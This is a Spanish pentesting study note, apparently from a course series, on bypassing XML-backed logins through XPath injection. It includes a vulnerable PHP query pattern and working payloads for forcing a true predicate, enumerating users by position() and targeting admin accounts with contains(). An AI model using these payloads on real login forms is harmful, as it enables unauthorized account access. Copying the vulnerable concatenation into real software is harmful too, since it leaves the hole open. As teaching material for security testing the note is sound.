---
tags:
  - Web/Red-Team
  - XPath
  - Pentesting/Explotacion
Descripción: "Alterar el predicado de un login que valida contra un documento XML, y qué hacer cuando solo queda inyectable el campo de usuario"
Fecha de actualización: 2026-12-27
Nota previa: "[[01 - Detección de XPath Injection]]"
Nota siguiente: "[[03 - Exfiltración de datos con XPath]]"
Area: "[[XPath Injection.base|XPath Injection]]"
---

El uso más directo de la XPath injection es el **bypass de autenticación**: cuando un login valida credenciales contra un documento XML, alterar el predicado permite <mark style="background: #FFB86CA6;">entrar sin conocer la contraseña —y a menudo sin conocer siquiera un usuario válido—</mark>. Es el análogo exacto del [[02 - Subvertir la lógica de consulta|bypass de login en SQLi]] con `' OR '1'='1`.

# La consulta de login vulnerable

Supongamos un `users.xml` con tres usuarios:

```xml
<users>
  <user><name first="Kaylie" last="Grenvile"/><username>kgrenvile</username><password>P@ssw0rd!</password></user>
  <user><name first="Admin" last="Admin"/><username>admin</username><password>admin</password></user>
  <user><name first="Academy" last="Student"/><username>htb-stdnt</username><password>Academy_student!</password></user>
</users>
```

La aplicación autentica con una consulta que empareja usuario y contraseña:

```xpath
/users/user[username/text()='htb-stdnt' and password/text()='Academy_student!']
```

Y el código PHP concatena la entrada sin sanitizar — el patrón vulnerable:

```php
$query = "/users/user[username/text()='" . $_POST['username'] . "' and password/text()='" . $_POST['password'] . "']";
```

# Bypass básico: `' or '1'='1`

Inyectando `' or '1'='1` en **ambos** campos, la consulta queda:

```xpath
/users/user[username/text()='' or '1'='1' and password/text()='' or '1'='1']
```

<mark style="background: #ADCCFFA6;">El predicado evalúa a `true` y la consulta devuelve **todos** los nodos `user`</mark>; la aplicación autentica con el primero de la lista (`kgrenvile`). Si conocemos un usuario concreto, lo apuntamos directamente:

```xpath
/users/user[username/text()='admin' or '1'='1' and password/text()='abc']
```

Aquí entramos como `admin` sin su contraseña.

> [!important]+ Por qué funciona: precedencia de operadores
> `and` liga más fuerte que `or`, así que el motor lee la primera consulta como `username='' or ('1'='1' and password='') or '1'='1'`. <mark style="background: #8000E1A6;">El último `or '1'='1'` es universalmente cierto</mark>, de modo que el predicado entero es `true` con independencia de usuario o contraseña. Entender esta precedencia es lo que permite construir el `payload` correcto cuando la estructura de la consulta varía — y lo que te dice **por qué** un `payload` del catálogo no funciona contra una consulta con los operandos en otro orden.

## Qué entrada devuelve a qué usuario

<mark style="background: #FF5582A6;">"Entré" no es un hallazgo: "entré como X" lo es</mark>. Con el mismo documento de ejemplo:

| Entrada en `username` | Resultado del predicado | Identidad obtenida |
| - | - | - |
| `' or '1'='1` | todos los `user` | el **primero** del documento (`kgrenvile`) |
| `admin' or '1'='1` | todos los `user` | el primero, **no** `admin` |
| `admin' and '1'='1` | solo `admin`, si la contraseña también se neutraliza | `admin` |
| `' or position()=2 or '` | el segundo nodo | `admin` en este documento |
| `' or contains(.,'admin') or '` | los que contengan `admin` | la cuenta administrativa |

> [!warning]+ El error que invalida el reporte
> `admin' or '1'='1` **no** te loguea como `admin`: hace el predicado universalmente cierto y devuelve todos los usuarios, y la aplicación coge el primero. Si reportas "ATO de la cuenta de administrador" y el triador reproduce y entra como un usuario cualquiera, el hallazgo baja de severidad o se cierra. <mark style="background: #FFB86CA6;">Para fijar la identidad hay que **estrechar** el conjunto, no ampliarlo</mark>: `and` en vez de `or`, o `position()`.

# Escenario realista: contraseñas hasheadas

En producción la contraseña casi nunca se compara en claro. Si el código la hashea **antes** de insertarla en la consulta, el punto de inyección de la contraseña desaparece:

```php
$query = "/users/user[username/text()='" . $_POST['username'] . "' and password/text()='" . md5($_POST['password']) . "']";
```

Inyectar `' or '1'='1` en la contraseña ya no sirve — se convierte en un hash literal. <mark style="background: #FF5582A6;">Toda la inyección debe ir ahora por el campo `username`</mark>, y como tampoco conocemos un usuario válido, hay que combinar dos objetivos: forzar `true` e **iterar** hasta dar con el usuario que nos interesa.

- **`' or true() or '`** — un doble `or` que hace la consulta universalmente cierta y devuelve todos los usuarios:

```xpath
/users/user[username/text()='' or true() or '' and password/text()='<hash>']
```

- **`' or position()=2 or '`** — devuelve solo el segundo nodo `user`. Incrementando el índice iteramos usuario a usuario, y es la vía para **enumerar el documento** aunque no veamos su contenido:

```xpath
/users/user[username/text()='' or position()=2 or '' and password/text()='<hash>']
```

- **`' or contains(.,'admin') or '`** — devuelve los `user` cuyos nodos descendientes contengan la cadena `admin` en cualquier campo. <mark style="background: #FFB86CA6;">Nos lleva directos a la cuenta administrativa aunque su `username` esté ofuscado</mark> (p. ej. `obfuscatedadminuser`):

```xpath
/users/user[username/text()='' or contains(.,'admin') or '' and password/text()='<hash>']
```

> [!important]+ `contains(.,'…')` es el comodín de XPath
> El punto (`.`) es el nodo de contexto, y `contains()` sobre él convierte el valor textual de **todos** sus descendientes en una sola cadena. <mark style="background: #8000E1A6;">Eso lo hace equivalente al `(:caseIgnoreMatch:=admin)` de LDAP o a un `LIKE '%admin%'` sobre toda la fila</mark>: busca en cualquier campo sin tener que nombrarlo. Úsalo cuando no conozcas el esquema —que en caja negra es siempre al principio— o cuando el nombre del campo esté en la blacklist.

Variantes útiles del mismo truco:

```xpath
' or starts-with(username/text(),'adm') or '     # prefijo conocido
' or string-length(password/text())<6 or '       # usuarios con contraseña corta
' or contains(username/text(),'svc') or '         # cuentas de servicio
```

# Cuando el login no usa `and`

No todas las consultas emparejan los dos campos en un predicado. Dos variantes que aparecen en código real y requieren otro `payload`:

```xpath
# A) Dos consultas separadas: primero busca el usuario, luego compara el hash en PHP
/users/user[username/text()='INPUT']
#    → el 'or' no sirve de nada: la comparación de la contraseña está fuera de XPath.
#    → Lo explotable es *qué nodo devuelve*: position(), contains(), o devolver varios.

# B) La contraseña en un predicado anidado
/users/user[username/text()='INPUT']/password[text()='HASH']
#    → romper con  ']  y reconstruir:   INPUT = x']/../user[contains(.,'admin')]['
```

<mark style="background: #FFB8EBA6;">La variante A es la más común en aplicaciones mantenidas</mark>, y su impacto no es bypass sino **selección de identidad**: si el código coge el primer nodo devuelto y compara su hash, controlar qué nodo sale primero no te autentica. Pero si el código hace lo contrario —comprobar que existe y dar por buena la sesión— es un bypass total. Hay que leer el comportamiento, no asumirlo.

> [!warning]+ El hash de la contraseña no bloquea el ataque
> Hashear la contraseña antes de concatenar es una defensa **falsa**: cierra un punto de inyección pero deja el otro (`username`) abierto. La única mitigación real es parametrizar o escapar la entrada — ver [[08 - Prevención de XPath Injection]]. Un desarrollador que "arregló" el login hasheando sigue siendo vulnerable, y es un patrón que se ve en revisiones de código con una frecuencia desalentadora.

> [!danger]+ Nota de alcance
> Entrar en una cuenta ajena —aunque sea con un `payload` de una línea— es acceso no autorizado a datos de un tercero. En bug bounty, la mayoría de programas piden demostrar el bypass **sin** navegar por la cuenta: captura el `302` y la cookie de sesión, cierra sesión, y repórtalo. Si necesitas probar el impacto, usa dos cuentas tuyas.

Con acceso conseguido —o con la identidad acotada—, el siguiente objetivo es leer el resto del documento XML: [[03 - Exfiltración de datos con XPath]].

> [!info]+ Fuentes
> [PortSwigger — XPath injection](https://portswigger.net/web-security/xpath-injection) · [OWASP — XPATH Injection](https://owasp.org/www-community/attacks/XPATH_Injection) · funciones de cadena: [XPath 1.0 §4.2 (W3C)](https://www.w3.org/TR/1999/REC-xpath-19991116/#section-String-Functions).
